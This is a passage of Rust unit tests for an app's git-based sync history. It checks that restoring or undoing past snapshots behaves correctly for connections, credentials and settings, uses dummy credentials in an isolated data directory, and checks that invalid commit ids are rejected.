            mine.connections.push(connection("unsent", "mine"));
            mine.credentials.push(password("secret"));
            mine.settings.font_size = 21;
            store(&mine);
            let secrets = crate::models::CredentialSecrets {
                password: Some("hunter2".into()),
                ..Default::default()
            };
            keychain::replace_for_credential("secret", &secrets).unwrap();
            let restore = GitSyncPastAction::Restore;
            let changes = look(&fx, restore, &commits[2]).changes;
            assert!(changes.iter().all(|c| !c.both_changed), "{changes:?}");

            let now = go(&fx, restore, &commits[2], &[]);
            assert_eq!(hosts(&now), [("a", "old"), ("b", "old"), ("c", "old")]);
            assert!(now.credentials.is_empty());
            assert_ne!(now.settings.font_size, 21);
            assert_eq!(
                now.settings.git_sync_repo_path,
                mine.settings.git_sync_repo_path
            );
            assert_eq!(sync_in(&fx.repo, &now, &[]).unwrap().incoming, 0);
            assert_eq!(history_in(&fx.repo, 10).unwrap().len(), 4);
        });
    }

    /// The same change made on both computers, pulled with git by hand: undoing
    /// it here must not have it come back as the other computer's.
    #[test]
    fn an_undone_change_both_made_does_not_come_back() {
        with_isolated_data_dir(|| {
            let Some((fx, mut mine)) = start() else {
                return;
            };
            mine.connections[0].host = "both".into();
            store(&mine);
            fx.remote_commit("main", DATA, &snapshot(&mine));
            run(&fx.repo, &["pull", "-q", "--ff-only", "origin", "main"]);
            let head = run(&fx.repo, &["rev-parse", "HEAD"]);
            let now = go(&fx, GitSyncPastAction::Undo, head.trim(), &[]);
            assert_eq!(hosts(&now)[0], ("a", "old"));
            assert_eq!(sync_in(&fx.repo, &now, &[]).unwrap().incoming, 0);
        });
    }

    /// Another computer's change waits: going back must not answer for it.
    #[test]
    fn going_back_while_something_waits_leaves_it_waiting() {
        with_isolated_data_dir(|| {
            let Some((fx, mine, commits)) = three_commits() else {
                return;
            };
            let mut theirs = mine.clone();
            theirs.connections.push(connection("there", "theirs"));
            pull(&fx, &mine, &theirs);
            let now = go(&fx, GitSyncPastAction::Undo, &commits[0], &[]);
            assert_eq!(hosts(&now), [("a", "second"), ("b", "old")]);
            assert_eq!(
                said(&incoming_in(&fx.repo, &now, None).unwrap()),
                [("connections/there", ChangeKind::Added, false)]
            );
        });
    }

    #[test]
    fn the_first_snapshot_cannot_be_undone_nor_anything_but_a_commit() {
        with_isolated_data_dir(|| {
            let Some((fx, mine, commits)) = three_commits() else {
                return;
            };
            let asked = |commit: &str| {
                let past = past_of(GitSyncPastAction::Undo, commit);
                incoming_in(&fx.repo, &mine, Some(&past)).unwrap_err()
            };
            assert!(asked(&commits[2]).contains("first snapshot"));
            assert!(asked("HEAD").contains("Not a commit id"));
            assert!(asked(&"0".repeat(40)).contains("no snapshot"));
        });
    }
}
